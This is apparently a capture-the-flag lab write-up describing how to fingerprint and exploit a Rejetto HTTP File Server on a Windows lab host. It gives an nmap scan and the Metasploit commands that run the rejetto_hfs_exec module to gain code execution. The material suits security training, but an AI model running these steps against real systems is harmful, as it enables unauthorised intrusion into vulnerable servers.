# Windows: HTTP File Server

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. The target machine will be accessible at **demo.ine.local**.

Your task is to fingerprint the application using the tools available on the Kali machine and then exploit the application using the appropriate Metasploit module.

**Objective:** Exploit the application and retrieve the flag!

## Tools

* Nmap
* Metasploit Framework

## Writeup

```sh
nmap -sSVC demo.ine.local
```

<figure><img src="../../../../.gitbook/assets/image (69).png" alt=""><figcaption></figcaption></figure>

```sh
msfconsole
use exploit/windows/http/rejetto_hfs_exec
set rhosts demo.ine.local
run
```

<figure><img src="../../../../.gitbook/assets/image (70).png" alt=""><figcaption></figcaption></figure>
